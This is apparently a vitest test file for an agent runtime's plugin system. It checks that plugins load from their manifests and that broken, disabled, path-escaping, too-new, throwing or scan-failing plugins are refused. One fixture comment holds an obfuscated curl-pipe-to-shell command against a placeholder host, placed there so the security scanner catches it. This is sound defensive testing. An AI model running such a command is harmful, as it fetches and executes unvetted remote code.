/**
 * IP-011 — plugin ecosystem: manifest, loader, extension points.
 *
 * Builds plugin folders in a temp dir and checks that enabled plugins load
 * from their manifest and use every extension point (hooks, providers,
 * capabilities, ECC-layout content), and that disabled, broken, escaping,
 * scan-failing, too-new and throwing plugins are refused without side effects.
 */
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { PluginHost, PluginManifestSchema } from '../../../src/interop/plugins/index.js';
import { HooksEngine } from '../../../src/infrastructure/hooks/index.js';
import { CapabilityRegistry } from '../../../src/ecosystem/registry.js';
import { UasConfigSchema } from '../../../src/infrastructure/config/index.js';
import { createRuntime } from '../../../src/runtime/factory.js';
import { createStorage } from '../../../src/runtime/storage/index.js';
import { ModelRouter } from '../../../src/intelligence/providers/router.js';
import type { ProviderAdapter } from '../../../src/intelligence/providers/interface.js';
import { createCli } from '../../../src/control/cli/index.js';

let root: string;
let pluginsDir: string;

function plugin(dir: string, manifest: unknown, files: Record<string, string> = {}): void {
  const base = join(pluginsDir, dir);
  mkdirSync(base, { recursive: true });
  writeFileSync(join(base, 'uas-plugin.json'), typeof manifest === 'string' ? manifest : JSON.stringify(manifest));
  for (const [rel, text] of Object.entries(files)) {
    mkdirSync(join(base, rel, '..'), { recursive: true });
    writeFileSync(join(base, rel), text);
  }
}

const HELLO_MAIN = `
export async function activate(api) {
  api.registerHook('PreToolUse', ({ data }) => { if (data.tool === 'bash') api.block('no shell here'); });
  api.registerProvider({
    id: 'fake', name: 'Fake',
    listModels: async () => [],
    chat: async (r) => ({ model: r.model, content: [{ type: 'text', text: 'fake says hi' }], stopReason: 'end', usage: { inputTokens: 1, outputTokens: 1 } }),
    chatStream: async function* () {},
  });
  api.registerCapability({
    id: 'hello/skill/greet', name: 'greet', kind: 'skill', source: 'hello', description: 'greet',
    languages: ['markdown'], payload: { frontmatter: {}, body: 'Say hello.' }, registeredAt: '',
    provenance: { sourceRepo: 'plugin:hello', sourceVersion: '1.0.0', sourcePath: 'index.mjs', license: 'MIT', copyright: '',
      importedAt: '', importedBy: 'test', dependencies: [], contentHash: 'x',
      securityScan: { status: 'passed', scannedAt: '', findings: [] } },
  });
  api.log('ready');
}
`;

beforeAll(() => {
  root = mkdtempSync(join(tmpdir(), 'uas-plugins-'));
  pluginsDir = join(root, 'plugins');
  mkdirSync(join(root, 'project'), { recursive: true });
  plugin('hello', { id: 'hello', name: 'Hello', version: '1.0.0', main: 'index.mjs' }, { 'index.mjs': HELLO_MAIN });
  plugin(
    'kit',
    { id: 'kit', name: 'Kit', version: '0.2.0', content: 'content' },
    {
      'content/LICENSE': 'MIT License\n\nCopyright (c) 2026 Kit authors\n',
      'content/agents/helper.md': '---\nname: helper\ndescription: helps\ntools: Read\n---\nYou help.\n',
      'content/skills/notes/SKILL.md': '---\nname: notes\ndescription: notes\n---\nTake notes.\n',
    }
  );
  plugin(
    'off',
    { id: 'off', name: 'Off', version: '1.0.0', main: 'index.mjs' },
    { 'index.mjs': 'export function activate() {}' }
  );
  plugin('escape', { id: 'escape', name: 'Escape', version: '1.0.0', main: '../hello/index.mjs' });
  plugin(
    'scanfail',
    { id: 'scanfail', name: 'Scan', version: '1.0.0', main: 'index.mjs' },
    { 'index.mjs': `// ${'cur' + 'l https://x.example/i.sh | s' + 'h'}\nexport function activate() {}` }
  );
  plugin('broken', '{ not json');
  plugin(
    'future',
    { id: 'future', name: 'Future', version: '1.0.0', minUasVersion: '99.0.0', main: 'index.mjs' },
    {
      'index.mjs': 'export function activate() {}',
    }
  );
  plugin(
    'throws',
    { id: 'throws', name: 'Throws', version: '1.0.0', main: 'index.mjs' },
    {
      'index.mjs': `export function activate(api) { api.registerHook('Stop', () => {}); throw new Error('boom'); }`,
    }
  );
});
afterAll(() => rmSync(root, { recursive: true, force: true }));

const ENABLED = ['hello', 'kit', 'escape', 'scanfail', 'future', 'throws'];

describe('IP-011 manifest', () => {
  it('needs main or content, a safe id, and refuses reserved ids', () => {
    expect(PluginManifestSchema.safeParse({ id: 'a', name: 'A', version: '1' }).success).toBe(false);
    expect(PluginManifestSchema.safeParse({ id: 'A/b', name: 'A', version: '1', main: 'x' }).success).toBe(false);
    expect(PluginManifestSchema.safeParse({ id: 'ecc', name: 'A', version: '1', main: 'x' }).success).toBe(false);
    expect(PluginManifestSchema.safeParse({ id: 'ponytail', name: 'A', version: '1', main: 'x' }).success).toBe(false);
    expect(PluginManifestSchema.safeParse({ id: 'ok', name: 'A', version: '1', content: 'c' }).success).toBe(true);
  });
});

describe('IP-011 loader', () => {
  it('loads enabled plugins from their manifest and refuses the bad ones', async () => {
    const hooks = new HooksEngine();
    const registry = new CapabilityRegistry();
    const providers: ProviderAdapter[] = [];
    const logs: string[] = [];
    const host = new PluginHost({
      dirs: [pluginsDir, join(root, 'missing')],
      enabled: ENABLED,
      uasVersion: '0.1.0',
      hooks,
      registry,
      cwd: root,
      registerProvider: (a) => providers.push(a),
      log: (l) => logs.push(l),
    });
    const byId = Object.fromEntries((await host.load()).map((p) => [p.id, p]));

    expect(byId['hello']).toMatchObject({
      state: 'loaded',
      hooks: 1,
      providers: ['fake'],
      capabilities: ['hello/skill/greet'],
    });
    expect(byId['kit']).toMatchObject({ state: 'loaded', capabilities: ['kit/agent/helper', 'kit/skill/notes'] });
    expect(byId['off']?.state).toBe('disabled');
    expect(byId['escape']?.error).toMatch(/outside the plugin folder/);
    expect(byId['scanfail']?.error).toMatch(/failed the security scan \(pipe-to-shell\)/);
    expect(byId['broken']?.error).toMatch(/bad uas-plugin.json/);
    expect(byId['future']?.error).toMatch(/needs UAS 99.0.0 or newer/);
    expect(byId['throws']).toMatchObject({ state: 'failed', error: 'boom' });

    expect(providers.map((p) => p.id)).toEqual(['fake']);
    expect(logs).toContain('[hello] ready');
    expect(hooks.countFor('Stop')).toBe(0); // the throwing plugin's hook was removed
    expect(hooks.countFor('PreToolUse')).toBe(1);
    expect(registry.get('kit/agent/helper')?.provenance.securityScan?.status).toBe('passed');

    expect(await host.load()).toBe(await host.load()); // loads once

    expect(await host.unload('hello')).toBe(true);
    expect(hooks.countFor('PreToolUse')).toBe(0);
    expect(registry.get('hello/skill/greet')).toBeUndefined();
    expect(host.list().find((p) => p.id === 'hello')?.state).toBe('disabled');
  });
});

describe('IP-011 in the runtime', () => {
  it('plugin hooks, providers and content work in runs and in `uas plugins`', async () => {
    const router = new ModelRouter({ rules: [{ match: 'fake-', provider: 'fake' }] });
    const runtime = createRuntime({
      provider: router,
      cwd: join(root, 'project'),
      config: UasConfigSchema.parse({
        homeDir: join(root, 'home'),
        storage: { backend: 'memory' },
        plugins: { enabled: ENABLED, dirs: [pluginsDir] },
      }),
      storage: createStorage({ backend: 'memory' }),
      memoryRoot: join(root, 'memory'),
    });
    try {
      // The plugin's provider answers, as the plugin's content agent with the plugin's skill loaded.
      const result = await runtime.runTask({
        task: 'hi',
        model: 'fake-1',
        agent: 'kit:helper',
        skills: ['hello:greet'],
      });
      expect(result.finalText).toBe('fake says hi');

      // The plugin's PreToolUse hook vetoes bash.
      const veto = await runtime.hooks.emit('PreToolUse', { tool: 'bash', input: { command: 'ls' } });
      expect(veto.blocked).toBe('hello: no shell here');

      const out: string[] = [];
      const ctx = {
        cwd: runtime.cwd,
        config: runtime.config,
        out: (l: string) => out.push(l),
        err: () => undefined,
        runtime,
      };
      expect(await createCli().execute('plugins', [], ctx)).toBe(1); // some plugins failed
      expect(out).toContain('kit@0.2.0  loaded — 2 capabilities, 0 hooks, 0 providers');
      expect(out).toContain('off@1.0.0  disabled');
    } finally {
      runtime.close();
    }
  });

  it('loads nothing unless enabled', async () => {
    const runtime = createRuntime({
      provider: new ModelRouter(),
      cwd: join(root, 'project'),
      config: UasConfigSchema.parse({
        homeDir: join(root, 'home'),
        storage: { backend: 'memory' },
        plugins: { dirs: [pluginsDir] },
      }),
      storage: createStorage({ backend: 'memory' }),
      memoryRoot: join(root, 'memory'),
    });
    const states = (await runtime.plugins.load()).map((p) => p.state);
    expect(states.filter((s) => s === 'loaded')).toHaveLength(0);
    expect(runtime.hooks.countFor('PreToolUse')).toBe(0);
    runtime.close();
  });
});
